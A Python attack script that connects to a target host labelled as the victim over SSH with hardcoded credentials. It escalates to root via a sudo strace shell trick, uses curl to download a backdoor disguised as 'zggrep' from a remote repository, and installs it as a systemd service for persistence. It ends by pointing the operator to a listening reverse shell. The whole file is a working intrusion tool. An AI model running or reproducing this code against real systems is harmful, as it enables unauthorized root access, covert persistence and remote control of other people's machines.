# start_script.py
import subprocess, paramiko, config, time

hostname = config.VICTIM_IP
port = 22
username = "user"
password = "hill"
repo_path = config.REPO_PATH

# Initialize the SSH client
client = paramiko.SSHClient()

# Automatically add the server's host key (useful for automation, though less strict)
client.set_missing_host_key_policy(paramiko.AutoAddPolicy())

try:
    # Connect to the server
    client.connect(hostname, port=port, username=username, password=password)
    shell = client.invoke_shell()
    
    print("Connected to host")
    
    time.sleep(1)
    if shell.recv_ready():
        shell.recv(65535)
        
    # perform root escalation
    shell.send(b"sudo /bin/strace -o /dev/null /bin/bash -p\n")
        
    time.sleep(2)
    
    shell.send(b"cd ../../bin\n")
    time.sleep(1)
    
    shell.send(b"cd zggrep\n")   
    time.sleep(1)
    
    # get backdoor
    backdoor_link = f"{repo_path}/main/client.py\n"
    shell.send((f"curl -o zggrep.py {backdoor_link}").encode())
    print("Downloading backdoor...")
    time.sleep(1)
    output = ""
    while shell.recv_ready():
        output += shell.recv(4096).decode("utf-8")     
    print(output)
    
    # get config
    config_link = f"{repo_path}/main/config.py\n"
    shell.send((f"curl -O {config_link}").encode())
    print("Downloading config file...")
    time.sleep(1)
    output = ""
    while shell.recv_ready():
        output += shell.recv(4096).decode("utf-8")     
    print(output)
    
    # TODO uncomment when testing without start at bottom
    # shell.send(b"python zggrep.py\n")
    # time.sleep(1)
    
    shell.send(b"cd ../../etc/systemd/system\n")
    # TODO delete after testing
    output = ""
    while shell.recv_ready():
        output += shell.recv(4096).decode("utf-8")     
    print(output)
    
    service_link = f"{repo_path}/main/persist.service\n"
    shell.send((f"curl -o zggrep.service {service_link}").encode())
    print("Downloading service job file...")
    time.sleep(1)
    output = ""
    while shell.recv_ready():
        output += shell.recv(4096).decode("utf-8")     
    print(output)
    
    shell.send(b"sudo systemctl daemon-reload\n")
    # TODO delete after testing
    output = ""
    while shell.recv_ready():
        output += shell.recv(4096).decode("utf-8")     
    print(output)
    
    shell.send(b"sudo systemctl enable zggrep.service\n")
    # TODO delete after testing
    output = ""
    while shell.recv_ready():
        output += shell.recv(4096).decode("utf-8")     
    print(output)
    
    # TODO test without following lines
    shell.send(b"sudo systemctl start zggrep.service\n")
    # TODO delete after testing
    output = ""
    while shell.recv_ready():
        output += shell.recv(4096).decode("utf-8")     
    print(output)
    
    # TODO test without following lines
    shell.send(b"journalctl -u zggrep --no-pager\n")
    # TODO delete after testing
    output = ""
    while shell.recv_ready():
        output += shell.recv(4096).decode("utf-8")     
    print(output)
    
    print("Payload has run, use the listening terminal to access host.")
    while True:
        user_input = input("Type 'exit' to close reverse shell: ")
    
        if user_input.strip().lower() == 'exit':
            print("Closing program...")
            break
        else:
            print(f"You typed: {user_input}")
    
finally:
    # close the connection
    shell.close()
    client.close()
    

